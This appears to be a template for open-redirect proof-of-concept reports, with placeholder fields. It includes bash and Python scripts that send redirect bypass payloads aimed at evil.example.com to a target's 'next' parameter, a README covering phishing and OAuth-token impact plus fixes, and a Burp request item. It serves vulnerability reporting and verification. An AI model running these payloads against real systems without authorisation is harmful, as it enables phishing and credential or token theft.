---
type: open_redirect
---

# Open Redirect PoC Template

## poc.sh

```bash
#!/usr/bin/env bash
# {TITLE}
# Generated: {TIMESTAMP}
set -euo pipefail

TARGET="https://{TARGET_HOST}"
ATTACKER="evil.example.com"

probe() {
  local payload="$1"
  local enc
  enc=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$payload")
  echo "--- payload: $payload ---"
  curl -sS -i -o /tmp/oredir.head -w "status=%{http_code}\n" \
    "${TARGET}{ENDPOINT}?next=${enc}"
  grep -i '^location:' /tmp/oredir.head || echo "(no Location header)"
  echo ""
}

echo "=== Step 1: Baseline (internal path) ==="
probe "/dashboard"

echo "=== Step 2: Absolute URL ==="
probe "https://${ATTACKER}/"

echo "=== Step 3: Protocol-relative ==="
probe "//${ATTACKER}/"

echo "=== Step 4: Bypass variants ==="
for p in "/\\${ATTACKER}" "https:${ATTACKER}" "///${ATTACKER}" "https://${TARGET#https://}@${ATTACKER}"; do
  probe "$p"
done

echo "Oracle: status 30x AND Location host == evil.example.com"
```

## poc.py

```python
#!/usr/bin/env python3
"""{TITLE}
Generated: {TIMESTAMP}

Open Redirect on {ENDPOINT}?next=...
Confirms by parsing Location host across multiple bypass variants.
"""
import sys
from urllib.parse import urlparse

import requests

TARGET = "https://{TARGET_HOST}"
ENDPOINT = "{ENDPOINT}"
TARGET_HOST = "{TARGET_HOST}"
ATTACKER = "evil.example.com"

PAYLOADS = [
    "{PAYLOAD}",
    f"https://{ATTACKER}/",
    f"//{ATTACKER}/",
    f"/\\{ATTACKER}",
    f"https:{ATTACKER}",
    f"///{ATTACKER}",
    f"https://{TARGET_HOST}@{ATTACKER}",
]


def probe(payload: str):
    r = requests.get(
        f"{TARGET}{ENDPOINT}",
        params={"next": payload},
        allow_redirects=False,
        timeout=10,
    )
    loc = r.headers.get("Location", "")
    return r.status_code, loc


def main() -> int:
    hits = []
    for p in PAYLOADS:
        if not p:
            continue
        status, loc = probe(p)
        host = urlparse(loc).hostname or ""
        host_or_anybar = host or loc.lstrip("/").split("/", 1)[0]
        external = bool(host_or_anybar) and ATTACKER in host_or_anybar.lower()
        marker = "VULN" if (300 <= status < 400 and external) else "ok"
        print(f"[{marker}] payload={p!r}  status={status}  Location={loc!r}")
        if marker == "VULN":
            hits.append((p, loc))

    if hits:
        print(f"\n[VULNERABLE] {len(hits)}/{len(PAYLOADS)} variant(s) redirect off-host")
        return 0
    print("\n[NOT_VULNERABLE] no off-host Location across all variants")
    return 1


if __name__ == "__main__":
    sys.exit(main())
```

## README.md

```markdown
# {TITLE}

**Type**: Open Redirect
**Severity**: {SEVERITY}
**Endpoint**: `{METHOD} {ENDPOINT}` (parameter: `next`)
**Host**: `{TARGET_HOST}`
**Reported**: {TIMESTAMP}

## Summary

The `next` parameter at `{ENDPOINT}` is reflected into the `Location`
response header without validating that the destination is a same-origin
URL. An attacker can craft a phishing link that appears to belong to
`{TARGET_HOST}` but redirects victims to an attacker-controlled domain
after authentication.

## Reproduction

### Prerequisites
- `curl` and `python3 + requests`

### Steps

1. Run `python3 poc.py`.
2. At least one variant returns a 30x with `Location` pointing off-host
   (host suffix `evil.example.com`).
3. Open the same URL in a browser and observe the navigation to
   `evil.example.com` — the user is silently redirected.

## Evidence

Oracle verdict: **confirmed**
Matched signals:
{EVIDENCE_EXCERPT}

## Impact

- **Phishing**: a link of the form
  `https://{TARGET_HOST}{ENDPOINT}?next=https://evil.example.com/login`
  is indistinguishable from a legitimate {TARGET_HOST} link in URL
  filters, mail gateways, and user inspection.
- **Credential theft**: the attacker hosts a clone of the {TARGET_HOST}
  login page on `evil.example.com`.
- **OAuth abuse**: combined with an OAuth flow, redirect-to-attacker can
  leak `code` / `access_token` parameters.
- **SSRF chain**: an internal service that follows redirects can be
  pivoted from this endpoint.

## Suggested Fix

1. Treat `next` as an **opaque path**: validate it begins with `/` and
   does **not** start with `//`, `/\`, or contain a `:` before the first
   `/`. Reject everything else.
2. Better: maintain a server-side allowlist of permitted destinations,
   referenced by short ID rather than full URL.
3. After issuing the redirect, also set
   `Referrer-Policy: strict-origin-when-cross-origin` so leaked tokens
   don't propagate.
4. For OAuth, register exact `redirect_uri` values and use exact (not
   prefix) matching.
```

## burp.xml

```xml
<?xml version="1.0"?>
<items>
  <item>
    <time>{TIMESTAMP}</time>
    <url>https://{TARGET_HOST}{ENDPOINT}?next=https%3A%2F%2Fevil.example.com%2F</url>
    <host>{TARGET_HOST}</host>
    <port>443</port>
    <protocol>https</protocol>
    <method>GET</method>
    <path>{ENDPOINT}</path>
    <request base64="false"><![CDATA[GET {ENDPOINT}?next=https%3A%2F%2Fevil.example.com%2F HTTP/1.1
Host: {TARGET_HOST}

]]></request>
    <comment>Open Redirect — absolute URL; expect 30x + Location: https://evil.example.com/</comment>
  </item>
</items>
```
